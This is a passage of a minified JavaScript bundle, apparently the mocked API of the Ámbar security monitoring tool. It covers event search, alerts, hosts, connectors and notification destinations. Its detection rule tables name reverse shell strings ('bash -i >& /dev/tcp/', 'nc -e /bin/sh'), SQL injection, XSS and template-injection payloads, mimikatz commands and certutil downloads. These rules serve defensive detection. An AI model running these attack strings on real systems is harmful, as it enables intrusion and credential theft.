Date().toISOString(),r={id:`01930f6e-8a4b-7c2d-9e1f-${Io.toString(16).padStart(12,`0`)}`,kind:t.data.kind,name:t.data.name,enabled:!0,settings:t.data.settings,status:`waiting`,lastRunAt:null,lastSuccessAt:null,nextRunAt:null,failures:0,lastError:null,progress:t.data.settings.contentTypes.map(e=>({contentType:e,readThrough:null})),contentLost:0,eventsStored:0,createdAt:n,updatedAt:n};return K.push(r),R({actor:M(),action:`connector.create`,target:r.id,details:{kind:r.kind,name:r.name}}),y.json(r,{status:201})}),v.patch(`/api/connectors/:id`,async({params:e,request:t})=>{if(!j())return Mo();let n=_.safeParse(e),r=xt.safeParse(await Fo(t));if(!n.success||!r.success)return q(400,`Bad Request`,`Invalid body`);if(r.data.credentials!==void 0&&!Ao)return No();if(ko.some(e=>e.id===n.data.id))return Po();let i=K.find(e=>e.id===n.data.id);return i?(r.data.enabled!==void 0&&(i.enabled=r.data.enabled),r.data.settings!==void 0&&(i.settings=r.data.settings),i.failures=0,i.nextRunAt=null,i.status=i.enabled?i.lastRunAt===null?`waiting`:i.status:`disabled`,i.updatedAt=new Date().toISOString(),R({actor:M(),action:`connector.update`,target:i.id,details:{name:i.name,...r.data.enabled===void 0?{}:{enabled:r.data.enabled},...r.data.credentials===void 0?{}:{credentials:`replaced`}}}),y.json(i)):q(404,`Not Found`,`Connector not found`)}),v.delete(`/api/connectors/:id`,({params:e})=>{if(!j())return Mo();let t=_.safeParse(e),n=t.success?K.find(e=>e.id===t.data.id)??ko.find(e=>e.id===t.data.id):void 0;return n?(K=K.filter(e=>e!==n),ko=ko.filter(e=>e!==n),R({actor:M(),action:`connector.delete`,target:n.id,details:{kind:n.kind,name:n.name}}),new y(null,{status:204})):q(404,`Not Found`,`Connector not found`)}),v.post(`/api/connectors/:id/test`,({params:e})=>{if(!j())return Mo();if(!Ao)return No();let t=_.safeParse(e);if(t.success&&ko.some(e=>e.id===t.data.id))return Po();let n=t.success?K.find(e=>e.id===t.data.id):void 0;if(!n)return q(404,`Not Found`,`Connector not found`);let r=new Date().toISOString(),i=n.lastError?.code===`auth_failed`?{ok:!1,error:{...n.lastError,at:r},subscriptions:[],checkedAt:r}:{ok:!0,error:null,subscriptions:n.settings.contentTypes,checkedAt:r};return y.json(i)})]}var Ro=e=>e.replaceAll(/[\\^$.*+?()[\]{}|/]/g,`\\$&`),zo=e=>e.map(e=>typeof e==`string`?Ro(e):e.any===`many`?`.*`:`.`).join(``);function Bo(e,t){let n={source:e.source,host:e.host,category:e.category,action:e.action,outcome:e.outcome,user:e.user,ip:e.srcIp,port:e.srcPort,message:e.message},r=(Object.hasOwn(n,t)?n[t]:void 0)??e.fields[t];return r==null?void 0:String(r)}function Vo(e){let t=e.split(`.`).map(Number);return t.length===4&&t.every(e=>e>=0&&e<=255)?t.reduce((e,t)=>e*256+t,0):void 0}function Ho(e,t){switch(t.kind){case`present`:return!0;case`like`:return RegExp(`^${zo(t.pattern)}$`,`isu`).test(e);case`compare`:{let n=Number(e);if(Number.isNaN(n))return!1;let{op:r,number:i}=t;return r===`<`?n<i:r===`<=`?n<=i:r===`>`?n>i:n>=i}case`network`:{let[n,r]=[Vo(e),Vo(t.address)];if(n===void 0||r===void 0)return e===t.address;let i=2**(32-t.bits);return Math.floor(n/i)===Math.floor(r/i)}}}function Uo(e,t){switch(e.kind){case`everything`:return!0;case`and`:return e.parts.every(e=>Uo(e,t));case`or`:return e.parts.some(e=>Uo(e,t));case`not`:return!Uo(e.part,t);case`field`:{let n=Bo(t,e.field);return n!==void 0&&Ho(n,e.test)}case`text`:{let n=RegExp(`(?:^|[^\\p{L}\\p{N}])${zo(e.pattern)}`,`isu`);return[t.message,t.host,t.user,t.srcIp,...Object.values(t.fields)].some(e=>e!=null&&n.test(String(e)))}}}var Wo=[{id:`centinela-host-silent`,level:`medium`,title:{en:`A host stopped sending events`,es:`Un host dejó de enviar eventos`},description:{en:`Ámbar has received nothing from this host for longer than its limit. The machine may be off or disconnected, or someone may have stopped or reconfigured its log shipper to hide what they do. Check that the host is up and its shipper running; if the silence is expected (a laptop that comes and goes), set the host to have no limit.`,es:`Ámbar no ha recibido nada de este host durante más tiempo que su límite. La máquina puede estar apagada o desconectada, o alguien pudo detener o cambiar su agente de envío de logs para ocultar lo que hace. Revisa que el host esté encendido y su agente funcionando; si el silencio es normal (una laptop que va y viene), quítale el límite al host.`},techniques:[`T1685`],tactics:[`defense-impairment`]},{id:`centinela-archive-stuck`,level:`medium`,title:{en:`The archive of events is not working`,es:`El archivo de eventos no funciona`},description:{en:`For more than an hour Ámbar has not been able to write the days of events that should leave its database, so they stay in it and it grows. If its disk fills, no more events are stored. The disk of the archive may be full or not mounted, or the server may have lost its permissions on the folder. The Events page says which of them it is, and the log of the server says more.`,es:`Desde hace más de una hora Ámbar no puede escribir los días de eventos que deberían salir de su base de datos, así que se quedan ahí y la base crece. Si su disco se llena, ya no se guarda ningún evento. El disco del archivo puede estar lleno o sin montar, o el servidor pudo perder los permisos sobre la carpeta. La página de Eventos dice cuál es el caso, y el registro del servidor dice más.`},techniques:[],tactics:[]}];function Go(e){return Wo.find(t=>t.id===e)??null}var Ko=6e4,qo=60,J=(...e)=>({field:null,kind:`contains`,oneOf:e}),Jo=(...e)=>({field:`CommandLine`,kind:`contains`,oneOf:e}),Yo=(...e)=>({field:`CommandLine`,kind:`contains`,allOf:e}),Xo=(...e)=>({field:`Image`,kind:`ends`,oneOf:e}),Zo=e=>({field:`event.action`,kind:`is`,oneOf:[e]}),Qo={field:`cs-method`,kind:`is`,oneOf:[`GET`]},$o={"centinela-user-created":{reasons:[Zo(`user_created`)]},"centinela-user-added-to-privileged-group":{reasons:[Zo(`user_added_to_group`)]},"centinela-sudo-user-not-in-sudoers":{reasons:[Zo(`sudo_not_in_sudoers`)]},"centinela-sudo-auth-failure":{reasons:[Zo(`sudo_auth_failure`)]},lnx_shell_susp_commands:{reasons:[{field:null,kind:`pattern`,oneOf:[`*wget *; chmod +x*`]}]},lnx_shell_susp_rev_shells:{reasons:[J(`bash -i >& /dev/tcp/`,`nc -e /bin/sh `)]},lnx_privileged_user_creation:{reasons:[J(`new user`),J(`GID=0,`,`UID=0,`,`GID=10,`,`GID=27,`)]},lnx_file_copy:{reasons:[J(`scp `,`rsync `,`sftp `),J(`@`,`:`)]},web_susp_useragents:{reasons:[{field:`cs-user-agent`,kind:`contains`,oneOf:[`Nikto/`,`sqlmap/`,`gobuster/`,`WPScan v`,`Nmap Scripting Engine`,`zgrab/`]}]},web_sql_injection_in_access_logs:{reasons:[Qo,{field:null,kind:`pattern`,oneOf:[`select%20*%20`]},J(`select%20version()`,`UNION%20ALL%20SELECT`,`UNION%20SELECT`)],exceptions:!0},web_path_traversal_exploitation_attempt:{reasons:[{field:`cs-uri-query`,kind:`contains`,oneOf:[`../../../etc/`,`..%252f..%252f..%252fetc%252f`]}]},web_jndi_exploit:{reasons:[J(`/Basic/Command/Base64/`,`/Basic/ReverseShell/`)]},web_xss_in_access_logs:{reasons:[Qo,J(`=<script>`,`=%3Cscript%3E`,`document.cookie`,` onerror=`)],exceptions:!0},web_win_webshells_in_access_logs:{reasons:[Qo,J(`=whoami`,`=net+user`,`=cmd%20/c%`)]},web_ssti_in_access_logs:{reasons:[Qo,J(`={{`,`=%7B%7B`,"=${")],exceptions:!0},proc_creation_win_office_spawn_exe_from_users_directory:{reasons:[{field:`ParentImage`,kind:`ends`,oneOf:[`\\WINWORD.EXE`,`\\EXCEL.EXE`]},{field:`Image`,kind:`starts`,oneOf:[`C:\\users\\`]},Xo(`.exe`)],exceptions:!0},proc_creation_win_powershell_base64_encoded_cmd:{reasons:[Xo(`\\powershell.exe`),Jo(` -e`),Jo(` JAB`,` SUVYI`,` SQBFAFgA`)],exceptions:!0},proc_creation_win_certutil_download:{reasons:[Xo(`\\certutil.exe`),Jo(`urlcache `,`verifyctl `),Jo(`http`)]},proc_creation_win_mshta_susp_execution:{reasons:[Xo(`\\mshta.exe`),Jo(`.jpg`,`.png`,`vbscript`,`.zip`)]},proc_creation_win_rundll32_susp_activity:{reasons:[Yo(`url.dll`,`FileProtocolHandler`)],exceptions:!0},proc_creation_win_hktl_mimikatz_command_line:{reasons:[Jo(`mimikatz`),Jo(`sekurlsa::`,`privilege::`)]},proc_creation_win_net_user_add:{reasons:[Xo(`\\net.exe`,`\\net1.exe`),Yo(`user`,`add`)]},proc_creation_win_conhost_legacy_option:{reasons:[{field:`IntegrityLevel`,kind:`is`,oneOf:[`High`,`S-1-16-12288`]},Yo(`conhost.exe`,`0xffffffff`,`-ForceV1`)]}},es={"centinela-ssh-bruteforce":{counts:`event_count`,limits:[{is:`gte`,number:10}],valueField:null,withinMs:5*Ko,same:[`source.ip`,`host.name`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-password-spraying":{counts:`value_count`,limits:[{is:`gte`,number:10}],valueField:`user.name`,withinMs:10*Ko,same:[`source.ip`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-bruteforce-success":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:30*Ko,same:[`source.ip`],rules:[`centinela-ssh-bruteforce`,`centinela-ssh-auth-success`]},"centinela-privileged-account-created":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:10*Ko,same:[`user.name`,`host.name`],rules:[`centinela-user-created`,`centinela-user-added-to-privileged-group`]},"centinela-web-scanning-burst":{counts:`event_count`,limits:[{is:`gte`,number:50}],valueField:null,withinMs:2*Ko,same:[`source.ip`,`host.name`],rules:[`centinela-web-not-found`]}},Y=e=>e.toLowerCase(),ts=(e,t)=>e===`pattern`?t.split(`*`).filter(e=>e!==``):[t];function ns(e,t){let n=t.map(t=>({start:Y(e).indexOf(Y(t)),length:t.length})).sort((e,t)=>e.start-t.start),r=[],i=0,a=t=>{let n=i===0?0:qo;t-i>144?(n>0&&r.push({text:e.slice(i,i+n),hit:!1}),r.push({cut:t-i-n-qo}),r.push({text:e.slice(t-qo,t),hit:!1})):t>i&&r.push({text:e.slice(i,t),hit:!1})};for(let{start:t,length:o}of n)t<i||(a(t),r.push({text:e.slice(t,t+o),hit:!0}),i=t+o);let o=e.length-i;return o>84?r.push({text:e.slice(i,i+qo),hit:!1},{cut:o-qo}):o>0&&r.push({text:e.slice(i),hit:!1}),r}function rs({field:e,kind:t,oneOf:n,allOf:r},i){let a=e===null?i.message:i.fields[e];if(a==null)return null;let o=String(a),s=e=>t===`ends`?Y(o).endsWith(Y(e)):t===`starts`?Y(o).startsWith(Y(e)):t===`is`?Y(o)===Y(e):ts(t,e).every(e=>Y(o).includes(Y(e))),c=r??n?.filter(s)??[];return c.length===0||!c.every(s)?null:{field:e,from:[],kind:t,wanted:[...c],encoding:null,said:ns(o,c.flatMap(e=>ts(t,e)))}}function is(e,t,n){let r=n.at(-1);if(!r)return null;let i=es[e.name??``];if(i)return{...i,type:`correlation`,percentile:null,silence:!1,same:i.same.map(e=>{let t=r.fields[e];return{field:e,value:t==null?null:String(t)}}),rules:i.rules.flatMap(e=>{let n=t.find(t=>t.name===e);return n?[{id:n.id,title:n.title}]:[]})};let a=e.path.split(`/`).at(-1)?.replace(/\.yml$/,``)??``,o=$o[e.name??``]??$o[a];if(!o)return null;let s=o.reasons.map(e=>rs(e,r)).filter(e=>e!==null);return s.length===0?null:{type:`sigma`,eventId:r.id,reasons:s,exceptions:o.exceptions??!1}}var as=864e5,os={"5m":3e5,"1h":36e5,"1d":as};function ss(e){return btoa(e).replace(/\+/g,`-`).replace(/\//g,`_`).replace(/=+$/,``)}function cs(e){try{return atob(e.replace(/-/g,`+`).replace(/_/g,`/`))}catch{return}}function ls(e){let t=e.to?Date.parse(e.to):Date.now();return{from:e.from?Date.parse(e.from):t-as,to:t}}function us(e,t){let n=Date.parse(e);return n>=t.from&&n<=t.to}function ds(e,t,n,r){let i=0;if(n){let[r=``,a=``]=(cs(n)??``).split(`|`);i=e.findIndex(e=>t(e)<r||t(e)===r&&e.id<a),i===-1&&(i=e.length)}let a=e.slice(i,i+r),o=a[a.length-1];return{items:a,nextCursor:i+r<e.length&&o?ss(`${t(o)}|${o.id}`):null}}var fs=e=>e.toLowerCase();function ps(e,t){let n=ls(t),r=ke(t.q??``);return e.events.filter(e=>us(e.ts,n)&&(!t.source||e.source===t.source)&&(!t.host||fs(e.host)===fs(t.host))&&(!t.user||e.user===t.user)&&(!t.ip||e.srcIp===t.ip)&&(!t.action||e.action===t.action)&&(!t.outcome||e.outcome===t.outcome)&&(!r.ok||Uo(r.search,e)))}function ms(e,t){return ds(ps(e,t),e=>e.ts,t.cursor,t.limit)}function hs(e,t){let n=ps(e,t);return{events:n.length,complete:!0,fields:t.fields.map(e=>{let r=new Map;for(let t of n){let n=Bo(t,e);n!==void 0&&r.set(n,(r.get(n)??0)+1)}let i=[...r].map(([e,t])=>({value:e,events:t}));return i.sort((e,t)=>t.events-e.events||(e.value<t.value?-1:1)),{field:e,events:i.reduce((e,t)=>e+t.events,0),different:i.length,values:i.slice(0,t.limit)}})}}function gs(e,t){let n=ps(e,t),r=Ss(n.map(e=>e.ts),ls(t),t);return{events:n.length,overTime:r}}function _s(e,t){let n=ls(t);return us(e.lastSeen,n)&&(!t.status||t.status.includes(e.status))&&(!t.level||t.level.includes(e.level))&&(!t.ruleId||e.ruleId===t.ruleId)&&(!t.technique||e.techniques.includes(t.technique))&&(!t.host||e.host!==null&&fs(e.host)===fs(t.host))&&(!t.ip||e.entities.ips.includes(t.ip))&&(!t.user||e.entities.users.includes(t.user))}function vs(e,t){let n=e.alerts.filter(e=>_s(e,t));if(t.sort===`recent`)return ds(n,e=>e.lastSeen,t.cursor,t.limit);let r=({level:e,lastSeen:t})=>`${Gt(e)} ${t}`;return ds(n.toSorted((e,t)=>r(e)<r(t)?1:r(e)>r(t)?-1:0),r,t.cursor,t.limit)}function ys(e,t){let n=e.alerts.filter(e=>_s(e,t)),r=n.map(e=>e.lastSeen);return{alerts:n.length,overTime:Ss(r,ls(t),t)}}function bs(e,t){let n=e.alerts.find(e=>e.id===t);if(!n)return;let r=(e.alertEvents.get(t)??[]).map(t=>e.events.find(e=>e.id===t)).filter(e=>e!==void 0).slice(0,100),i=n.ruleType===`system`,a=i?null:e.rules.find(e=>e.id===n.ruleId)??null;return{alert:n,rule:a,monitor:i?Go(n.ruleId):null,events:r,why:a===null?null:is(a,e.rules,r),...Ia(e,n),threats:xa(n.entities.ips),inCase:oo(e,n.id)}}function xs(e,t){let n=t.q?fs(t.q):void 0,r=e.rules.filter(e=>(!n||[e.title,e.name??``,e.description??``,e.id,e.path].some(e=>fs(e).includes(n))||oe(e.id,n))&&(!t.level||t.level.includes(e.level))&&(!t.technique||e.techniques.includes(t.technique))&&(!t.origin||e.origin===t.origin)&&(t.supported===void 0||e.supported===t.supported)&&(t.enabled===void 0||e.enabled===t.enabled)&&(t.waiting===void 0||sa(e)===t.waiting)).map(t=>({...t,matches:e.alerts.filter(e=>e.ruleId===t.id).length,waiting:sa(t)})),i=t.cursor?Number((cs(t.cursor)??``).replace(/^o:/,``)):0,a=Number.isInteger(i)&&i>0?i:0,o=r.slice(a,a+t.limit),s=a+o.length;return{items:o,nextCursor:s<r.length?ss(`o:${s}`):null}}function Ss(e,t,n){let r=os[n.bucket],i=n.utcOffset*6e4,a=new Map;for(let n of e){let e=Date.parse(n);if(e<t.from||e>t.to)continue;let o=Math.floor((e+i)/r)*r-i;a.set(o,(a.get(o)??0)+1)}return[...a.entries()].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t}))}function Cs(e,t=10){let n=new Map;for(let t of e)t!==void 0&&n.set(t,(n.get(t)??0)+1);return[...n.entries()].sort((e,t)=>t[1]-e[1]||e[0].localeCompare(t[0])).slice(0,t)}function ws(e,t){let n=ls(t),r=e.events.filter(e=>us(e.ts,n)),i=e.alerts.filter(e=>us(e.lastSeen,n)),a=Object.fromEntries(ye.map(e=>[e,i.filter(t=>t.level===e).length])),o=Object.fromEntries(l.map(e=>[e,i.filter(t=>t.status===e).length])),s=new Map(e.rules.map(e=>[e.id,e]));return{events:r.length,alerts:{total:i.length,byLevel:a,byStatus:o},eventsOverTime:Ss(r.map(e=>e.ts),n,t),alertsOverTime:Ss(i.map(e=>e.lastSeen),n,t),topSourceIps:Cs(r.map(e=>e.srcIp)).map(([e,t])=>({ip:e,count:t})),topUsers:Cs(r.map(e=>e.user)).map(([e,t])=>({user:e,count:t})),topRules:Cs(i.map(e=>e.ruleId)).map(([e,t])=>{let n=s.get(e);return{ruleId:e,title:n?.title??e,level:n?.level??`informational`,count:t}})}}function Ts(e,t){let n=ls(t),r=new Map,i=new Map;for(let t of e.rules)if(t.supported&&t.enabled)for(let e of t.techniques)r.set(e,(r.get(e)??0)+1),sa(t)&&i.set(e,(i.get(e)??0)+1);let a=new Map;for(let t of e.alerts)if(us(t.lastSeen,n))for(let e of t.techniques)a.set(e,(a.get(e)??0)+1);let o=e=>({id:e.id,name:e.name,url:e.url,rules:r.get(e.id)??0,waiting:i.get(e.id)??0,alerts:a.get(e.id)??0});return{tactics:e.attack.tactics.map(t=>{let n=e.attack.techniques.filter(e=>e.tactics.includes(t.shortname)),i=n.filter(e=>!e.subtechnique).sort((e,t)=>e.name.localeCompare(t.name)).flatMap(e=>[o(e),...n.filter(t=>t.subtechnique&&t.id.startsWith(`${e.id}.`)).filter(e=>r.has(e.id)||a.has(e.id)).sort((e,t)=>e.id.localeCompare(t.id)).map(o)]);return{id:t.id,shortname:t.shortname,name:t.name,techniques:i}})}}var Es=36e5,Ds=e=>`01930f6e-8a4b-7c2d-9e1f-5ea4c${e.toString(16).padStart(7,`0`)}`,Os=[{id:Ds(1),name:`Failed sign-ins`,q:`action:ssh_login outcome:failure`,createdBy:k,createdAt:new Date(Date.now()-50*Es).toISOString()},{id:Ds(2),name:`Web errors without the health check`,q:`sc-status>=500 not "GET /health"`,createdBy:k,createdAt:new Date(Date.now()-3*Es).toISOString()}],ks=10;function As(e){let t=ke(e??``);if(t.ok)return;let{code:n,position:r}=t.error;return T(400,`Bad Request`,`Invalid query`,[{path:`q`,message:`${We[n]} (character ${r+1})`}])}function js(e){let t=(t,n,r)=>v.get(t,({request:t})=>{let i=n.safeParse(D(t));return i.success?As(i.data.q)??r(e(),i.data):E(i.error)});return[t(`/api/events`,je,(e,t)=>y.json(ms(e,t))),t(`/api/events/values`,Ge,(e,t)=>y.json(hs(e,t))),t(`/api/events/histogram`,Nt,(e,t)=>y.json(gs(e,t))),t(`/api/events/export`,He,(e,t)=>{let{items:n}=ms(e,{...t,limit:200});return new y(n.map(e=>`${JSON.stringify(e)}\n`).join(``),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="events.ndjson"`}})}),v.get(`/api/events/:id`,({params:t})=>{let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e().events.find(e=>e.id===n.data.id);return r?y.json(r):T(404,`Not Found`,`No such event.`)}),v.get(`/api/searches`,()=>y.json({items:[...Os].sort((e,t)=>e.name.toLowerCase()<t.name.toLowerCase()?-1:1)})),v.post(`/api/searches`,async({request:e})=>{let t=xe.safeParse(await O(e));if(!t.success)return E(t.error);let n=As(t.data.q);if(n)return n;let{name:r,q:i}=t.data;if(Os.some(e=>e.name.toLowerCase()===r.toLowerCase()))return T(409,`Conflict`,`A saved search with this name exists`);ks+=1;let a={id:Ds(ks),name:r,q:i,createdBy:M(),createdAt:new Date().toISOString()};return Os=[...Os,a],R({actor:M(),action:`search.save`,target:a.id,details:{name:r,q:i}}),y.json(a,{status:201})}),v.delete(`/api/searches/:id`,({params:e})=>{let t=_.safeParse(e);if(!t.success)return E(t.error);let n=Os.find(({id:e})=>e===t.data.id);return n?(Os=Os.filter(({id:e})=>e!==n.id),R({actor:M(),action:`search.delete`,target:n.id,details:{name:n.name,q:n.q}}),new y(null,{status:204})):T(404,`Not Found`,`Saved search not found`)})]}var Ms=6e4;function Ns(e){return{sources:[],firstSeenAt:null,lastSeenAt:null,lastEventAt:null,lagSeconds:null,eventsLast24h:0,linesRejected:0,silentAfterSeconds:Ze,note:null,declared:!1,status:`ok`,...e}}function Ps(e=Date.now()){let t=t=>new Date(e-t*Ms).toISOString();return[Ns({name:`bastion-01`,sources:[`linux_auth`],firstSeenAt:t(12960),lastSeenAt:t(1),lastEventAt:t(1.05),lagSeconds:3,eventsLast24h:1210}),Ns({name:Or,sources:[`linux_auth`],firstSeenAt:t(43200),lastSeenAt:t(kr),lastEventAt:t(kr+1),lagSeconds:60,declared:!0,note:qr(`Standby database`,w.script),status:`silent`}),Ns({name:`laptop-07`,sources:[`windows_event`],firstSeenAt:t(28800),lastSeenAt:t(4320),lastEventAt:t(4322),lagSeconds:120,silentAfterSeconds:null,declared:!0,note:`Comes and goes`}),Ns({name:`new-host-01`,declared:!0,status:`waiting`}),Ns({name:`web-01`,sources:[`linux_auth`,`nginx_access`],firstSeenAt:t(12960),lastSeenAt:t(2),lastEventAt:t(2.2),lagSeconds:12,eventsLast24h:8450,silentAfterSeconds:3600,declared:!0}),Ns({name:`WS-0187`,sources:[`windows_event`],firstSeenAt:t(8640),lastSeenAt:t(6),lastEventAt:t(6.5),lagSeconds:30,eventsLast24h:412,linesRejected:3})]}var Fs=Ps(),Is=null;function Ls(){return Fs}function X(e,t,n){return y.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}async function Rs(e){try{return await e.json()}catch{return}}function zs(e){return[`# What ${e.host.name} sends, and the key with which it does: only administrators should read it.`,`pipeline:`,`  outputs:`,...e.token.sources.map(t=>[`    - name: http`,`      uri: "/api/ingest?source=${t}&host=${e.host.name}&ack=stored"`,`      header: "Authorization Bearer ${e.secret}"`].join(`
`)),``].join(`
`)}function Bs(){return[v.get(`/api/hosts`,()=>j()?y.json({items:[...Fs].sort((e,t)=>e.name.localeCompare(t.name))}):X(401,`Unauthorized`,`Sign in to continue`)),v.patch(`/api/hosts/:name`,async({params:e,request:t})=>{if(!j())return X(401,`Unauthorized`,`Sign in to continue`);let n=Ae.safeParse(e.name),r=o.safeParse(await Rs(t));if(!n.success||!r.success)return X(400,`Bad Request`,`Invalid body`);let i=Fs.find(e=>e.name===n.data);return i?(r.data.silentAfterSeconds!==void 0&&(i.silentAfterSeconds=r.data.silentAfterSeconds),r.data.note!==void 0&&(i.note=r.data.note),i.declared=!0,R({actor:M(),action:`host.update`,target:i.name,details:{...r.data}}),y.json(i)):X(404,`Not Found`,`Host not found`)}),v.delete(`/api/hosts/:name`,({params:e})=>{if(!j())return X(401,`Unauthorized`,`Sign in to continue`);let t=Fs.findIndex(({name:t})=>t===e.name),[n]=Fs.slice(t,t+1);return t===-1||!n?X(404,`Not Found`,`Host not found`):n.lastSeenAt===null?(Fs.splice(t,1),Xi(`host ${n.name}`.slice(0,100)),R({actor:M(),action:`host.delete`,target:n.name,details:{}}),new y(null,{status:204})):X(409,`Conflict`,`It has sent something, so it stays`)}),v.post(`/api/hosts`,async({request:e})=>{if(!j())return X(401,`Unauthorized`,`Sign in to continue`);let t=It.safeParse(await Rs(e));if(!t.success)return X(400,`Bad Request`,`Invalid body`);let{name:n,system:r,sources:i,again:a}=t.data;a&&Xi(`host ${n}`.slice(0,100));let o=Fs.find(e=>e.name===n);o||(o=Ns({name:n,declared:!0,status:`waiting`}),Fs.push(o));let{token:s,secret:c}=Yi({label:`host ${n}`.slice(0,100),sources:i,hosts:[n.replace(/[A-Z]+/g,e=>e.toLowerCase())]});R({actor:M(),action:`host.create`,target:n,details:{system:r,sources:i,token:s.id}});let l={host:o,token:s,secret:c},u={...l,config:{filename:`fluent-bit.yaml`,text:zs(l)},authority:Is};return y.json(u,{status:201})})]}var Vs=6e4,Z=60*Vs,Hs=24*Z,Us=`whsec_${`bW9jaw`.repeat(7)}bQ==`,Ws=e=>`01930f6e-8a4b-7c2d-9e1f-de57${e.toString(16).padStart(8,`0`)}`,Gs={level:`high`,hours:null,cases:!1,summaryAt:null,summaryOf:`day`,timeZone:`America/Lima`},Ks={enabled:!0,language:`es`,dashboardUrl:`https://ambar.example.org`,waiting:0,lastSentAt:null,proven:!1,failingSince:null,error:null,nextAttemptAt:null};function qs(e=Date.now()){let t=t=>new Date(e-t).toISOString(),n={createdAt:t(30*Hs),updatedAt:t(30*Hs)},r=(e,n,r)=>({id:Ws(e),title:n,createdAt:t(r+1e4),sentAt:t(r)}),i=[{...Ks,...n,id:Ws(1),kind:`slack`,name:`Security channel`,settings:{},host:`hooks.slack.com`,rules:{...Gs,cases:!0},lastSentAt:t(12*Vs),proven:!0},{...Ks,...n,id:Ws(2),kind:`telegram`,name:`On call`,settings:{chatId:`-1001234567890`},host:`api.telegram.org`,rules:{...Gs,level:`critical`},lastSentAt:t(9*Z),proven:!0},{...Ks,...n,id:Ws(3),kind:`email`,name:`IT manager`,settings:{host:`smtp.example.org`,port:587,security:`starttls`,username:`ambar@example.org`,from:`ambar@example.org`,to:[`it.manager@example.org`]},host:`smtp.example.org`,rules:{...Gs,level:null,summaryAt:`08:00`},lastSentAt:t(6*Z),proven:!0},{...Ks,...n,id:Ws(4),kind:`webhook`,name:`Tickets`,settings:{},host:`tickets.example.org`,rules:{...Gs,level:`medium`,hours:{days:[1,2,3,4,5],from:`09:00`,to:`18:00`,outside:`critical`}},waiting:3,lastSentAt:t(2*Z),proven:!0,failingSince:t(50*Vs),error:{code:`failing`,status:503,at:t(4*Vs)},nextAttemptAt:t(-16*Vs)}],[a,o,s,c]=i.map(({id:e})=>e);return{destinations:i,messages:[[a??``,[r(11,`Alerta alta en web-02`,12*Vs),r(12,`admin dejó a ana.torres a cargo del caso 2`,3*Z),r(13,`5 alertas nuevas, 1 de ellas crítica`,9*Z)]],[o??``,[r(21,`Alerta crítica en bastion-01`,9*Z)]],[s??``,[r(31,`Las últimas 24 horas`,6*Z)]],[c??``,[{...r(41,`2 alertas nuevas`,50*Vs),sentAt:null},r(42,`Alerta media en web-01`,2*Z)]]]}}var Js,Ys=0,Xs=1e3;function Q(){if(Js===void 0){let{destinations:e,messages:t}=qs();Js={destinations:e,messages:new Map(t)}}return Js}var Zs=()=>Q().destinations,Qs=(e,t,n)=>R({actor:M(),action:e,target:t,details:n}),$s=e=>T(409,`Conflict`,`The destination cannot be so`,[{path:e,message:e}]),ec=(e,t)=>Q().destinations.some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase());function tc(e){let t=_.safeParse(e);return t.success?Q().destinations.find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Destination not found`):E(t.error)}function nc(e){let{destinations:t}=Q(),n=t.filter(({id:t})=>t!==e.id);Q().destinations=[...n,e].toSorted((e,t)=>e.name.localeCompare(t.name))}var rc=(e,t,n)=>`host`in t?String(t.host):e===`telegram`?`api.telegram.org`:`url`in n?new URL(String(n.url)).host:``;function ic(){return[v.get(`/api/destinations`,()=>j()?y.json({items:Q().destinations,unreadable:Ys}):T(401,`Unauthorized`,`Sign in to continue`)),v.post(`/api/destinations`,async({request:e})=>{let t=Pt.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(Q().destinations.length>=20)return $s(`too-many`);if(ec(r.name))return $s(`name-taken`);Xs+=1;let i=new Date().toISOString(),a={...Ks,...r,id:Ws(Xs),host:rc(r.kind,r.settings,n),createdAt:i,updatedAt:i};nc(a),Qs(`destination.create`,a.id,{kind:r.kind,name:r.name});let o=r.kind===`webhook`?Us:null;return y.json({destination:a,signingSecret:o},{status:201})}),v.patch(`/api/destinations/:id`,async({params:e,request:t})=>{let n=tc(e);if(n instanceof y)return n;let r=c.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.kind!==n.kind)return $s(`other-kind`);if(a.name!==void 0&&ec(a.name,n.id))return $s(`name-taken`);let o=a.settings??n.settings,s={...n,...Object.fromEntries(Object.entries(a).filter(([,e])=>e!==void 0)),settings:o,host:rc(n.kind,o,i??{})||n.host,proven:n.proven&&i===void 0&&o===n.settings,failingSince:null,error:null,nextAttemptAt:null,updatedAt:new Date().toISOString()};return nc(s.enabled?s:{...s,waiting:0}),Qs(`destination.update`,n.id,{kind:n.kind,name:s.name}),y.json({destination:s,signingSecret:null})}),v.delete(`/api/destinations/:id`,({params:e})=>{let t=tc(e);return t instanceof y?t:(Q().destinations=Q().destinations.filter(({id:e})=>e!==t.id),Qs(`destination.delete`,t.id,{kind:t.kind,name:t.name}),new y(null,{status:204}))}),v.post(`/api/destinations/:id/test`,({params:e})=>{let t=tc(e);if(t instanceof y)return t;let n=t.error;return nc(n===null?{...t,proven:!0,failingSince:null,error:null,nextAttemptAt:null}:{...t,failingSince:t.failingSince??new Date().toISOString(),error:n}),Qs(`destination.test`,t.id,{name:t.name,ok:n===null}),y.json({ok:n===null,error:n})}),v.get(`/api/destinations/:id/messages`,({params:e})=>{let t=tc(e);if(t instanceof y)return t;let n=Q().messages.get(t.id)??[];return y.json({items:n})})]}var ac=6e4,oc=1440*ac,sc=1e9,cc={free:171*sc,total:250*sc,daysLeft:null},lc=null,uc=cc,dc=!0,fc=[`unreachable`,`busy`,`failing`];function pc(){let e=Ls().filter(({status:e})=>e===`silent`).length,t=jo().filter(({status:e})=>e===`failing`),n=Zs().filter(e=>e.enabled&&e.failingSince!==null&&!(e.proven&&fc.includes(e.error?.code??``)));return[...e>0?[{code:`hosts_silent`,hosts:e}]:[],...t.length>0?[{code:`connectors_failing`,names:t.map(({name:e})=>e)}]:[],...n.length>0?[{code:`notices_stuck`,names:n.map(({name:e})=>e)}]:[]]}function mc(e){return Array.from({length:30},(t,n)=>{let r=29-n;return{day:new 